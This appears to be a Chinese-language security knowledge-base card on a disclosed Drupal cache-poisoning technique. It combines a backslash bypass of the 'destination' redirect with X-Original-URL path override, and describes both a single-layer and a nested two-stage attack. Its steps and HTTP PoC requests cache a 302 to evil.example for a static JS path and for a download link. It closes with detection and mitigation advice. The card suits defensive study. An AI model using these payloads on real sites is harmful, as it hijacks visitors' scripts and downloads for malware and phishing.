---
id: web-generic-cache-poisoning-drupal-destination-x-original-url-persistent-redirect-nested-cache
title: Drupal destination + X-Original-URL 的持久重定向劫持与嵌套缓存投毒：把任意静态 JS/下载路径缓存成 302 到攻击者；两阶段先用内部缓存毒化 /redir，再让外部缓存把 /download?v=1 存成该 302
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: cache-poisoning-drupal-destination-x-original-url-persistent-nested-redirect
tags:
- web
- cache-poisoning
- drupal
- x-original-url
- destination
- open-redirect
- nested-cache
- varnish
- multi-stage
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:02:14+08:00'
  notes: 已对照原文核对：X-Original-URL /foo.js?v=1 缓存 302 劫持 JS 导入（持久重定向）、两阶段（先 /redir 毒内部缓存，再 /download?v=1 毒外部缓存）嵌套投毒、2018-05-29 披露与协调补丁均与原文一致；站点域占位。未实测。
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-drupal-destination-x-original-url-persistent-redirect-nested-cache/
draft: false
kb_aliases:
- 持久重定向劫持
- persistent redirect hijacking
- 嵌套缓存投毒
- nested cache poisoning
- Drupal 两阶段缓存投毒
- X-Original-URL destination 302
- 缓存投毒劫持 JS 导入
- 下载页替换
---

## 一句话结论

把 Drupal 的 `destination` 重定向（反斜杠绕过校验）与 `X-Original-URL` 路径覆盖组合：`GET /?destination=https://evil.example\@www.victim.example/` + `X-Original-URL: /foo.js?v=1` 会让缓存把 `/foo.js?v=1` 这个静态 JavaScript 的缓存条目变成 302 到攻击者域，之后凡从该路径导入 JS 的页面都被攻击者接管（持久重定向劫持）；若站点还有外部缓存（Varnish），可做两阶段嵌套投毒——先用内部缓存把 `/redir` 毒化成 302，再让外部缓存按 `/download?v=1` 去取它并缓存，最终“下载安装程序”按钮被导向攻击者的恶意文件（同理可换登录页、RSS 条目、动态脚本导入等）。

## 原理

- **组合原语**：
  1. `destination`：Drupal 所有重定向响应可用 `?destination=` 改跳转目标，配反斜杠解析绕过实现任意域 302（见关联卡）。
  2. `X-Original-URL`：覆盖请求路径；对内部缓存而言，它就是“被缓存的那条路径”，而对响应生成（或路由）而言，真实 URL 的 `destination` 参数生效。两个路径在缓存键与内容上错位，于是“对一个静态资源路径缓存了一个 302”。
- **持久重定向劫持（单层）**：目标站某些页面通过重定向去导入 JS。`GET /?destination=https://evil.example\@www.victim.example/` + `X-Original-URL: /foo.js?v=1`：缓存键是 `/foo.js?v=1`，内容是该 302。之后所有对 `/foo.js?v=1` 的请求都 302 到攻击者域——凡引用该 JS 的页面都会加载攻击者的脚本（原文称已完全控制该商业站的若干静态页面）。
- **嵌套缓存投毒（两层）**：
  - 第一步（毒内部缓存）：`GET /?destination=https://evil.example\@store.victim.example/` + `X-Original-URL: /redir` → Drupal 内置缓存按头路径 `/redir` 缓存这个 302 响应。
  - 第二步（毒外部缓存）：`GET /download?v=1` + `X-Original-URL: /redir` → 外部缓存（Varnish 等）按真实 URL `/download?v=1` 建键；回源时 Drupal 直接按内部缓存键 `/redir` 返回 302 到 evil；外部缓存就把 `/download?v=1` 存成 302。
  - 结果：用户点击站点“下载安装程序”被 302 到攻击者域下载伪造的恶意程序。
- **其它后果**：把任意路径变成对攻击者的 302/重定向，可向 RSS 源塞入欺骗性条目、用钓鱼页替换登录页、借动态脚本导入做存储型 XSS 等。
- **披露**：原文称该组问题于 2018-05-29 向 Drupal、Symfony 和 Zend 团队披露，并通过协调补丁发布禁用。

## 触发条件

- 目标为 Drupal（或带相同 X-Original-URL 路由 + 内部缓存行为的 PHP 应用），且存在 `destination` 重定向。
- `destination` 的反斜杠绕过有效（同时用 X-Original-URL 覆盖路径时也可试试带 `\` 的 destination）。
- 站点有内部缓存与（链式版本的）外部缓存，且 X-Original-URL / destination 不在缓存键或未正确处理。
- 被 302 的目标路径是访客页面的重要组成部分（JS 导入、下载链接、登录页、RSS 等）。

## 利用步骤

1. 确认 Drupal 与 `destination` 跳转，验证反斜杠绕过：`GET //?destination=https://evil.example\@www.victim.example/` → `302 Location: https://evil.example\@www.victim.example/`。
2. 确认 X-Original-URL 可覆盖路径并影响缓存键（先用带 buster 的 URL 测试）。
3. **单层持久劫持**：对静态 JS 路径：`GET /?destination=https://evil.example\@www.victim.example/` + `X-Original-URL: /foo.js?v=1`；随后不带特殊头请求 `/foo.js?v=1`，确认得到 302。
4. **嵌套投毒（有外部缓存时）**：
   - 阶段 1：`GET /?destination=https://evil.example\@store.victim.example/` + `X-Original-URL: /redir`（毒内部缓存 `/redir`）；
   - 阶段 2：`GET /download?v=1` + `X-Original-URL: /redir`（外部缓存把 `/download?v=1` 存成 302）；
   - 随后普通请求 `/download?v=1` 返回 302 到 evil。
5. 在攻击者域准备伪造的下载/脚本/页面，按场景利用（恶意软件、XSS、钓鱼）。

## PoC

```http
# 单层：给静态 JS 路径缓存 302 到攻击者
GET /?destination=https://evil.example\@www.victim.example/ HTTP/1.1
Host: www.victim.example
X-Original-URL: /foo.js?v=1

# 之后普通请求：
GET /foo.js?v=1 HTTP/1.1
Host: www.victim.example

HTTP/1.1 302 Found
Location: https://evil.example\@www.victim.example/
```

```http
# 嵌套：阶段 1 —— 毒化 Drupal 内部缓存的 /redir
GET /?destination=https://evil.example\@store.victim.example/ HTTP/1.1
Host: store.victim.example
X-Original-URL: /redir

# 阶段 2 —— 让外部缓存把 /download?v=1 存成该 302
GET /download?v=1 HTTP/1.1
Host: store.victim.example
X-Original-URL: /redir

# 结果：任何用户请求 /download?v=1 都 302 到攻击者域
```

## 变体与关联

- 原语卡：[[web-generic-cache-poisoning-drupal-destination-open-redirect-backslash-url-parser-bypass]]（destination 反斜杠绕过）、[[web-generic-cache-poisoning-x-original-url-x-rewrite-url-path-override-waf-bypass-content-swap]]（X-Original-URL 路径覆盖）、[[web-generic-cache-poisoning-drupal-internal-cache-x-original-url-query-string-poison]]（内部缓存查询串未入键）。
- 相关：[[web-generic-cache-poisoning-multi-header-scheme-host-redirect-js]]（另一种把静态 JS 缓存成 301/302 的方式）、[[web-generic-cache-poisoning-smuggling-redirect-static-asset]]。
- 变体：被替换的路径可换成登录页、RSS 条目、下载链接、任何被动态 import 的脚本（存储型 XSS）；若外部缓存把 302 当不可缓存，可换用 200 响应或其它状态码试。

## 检测与防御

- 框架/应用：不信任客户端 `X-Original-URL`（或仅信任受信代理）；修复 `destination` 解析（拒绝反斜杠/userinfo/外部域）。
- 缓存层：把 X-Original-URL 及其路径/查询串纳入键或剥离；不缓存外部 Location 的 302；内部缓存与外部缓存对键的定义必须一致。
- 检测：请求同时带 `destination=`（外部域+`\`）与 `X-Original-URL`；缓存中出现指向外部域的 302，尤其是静态资源/下载路径被 302。
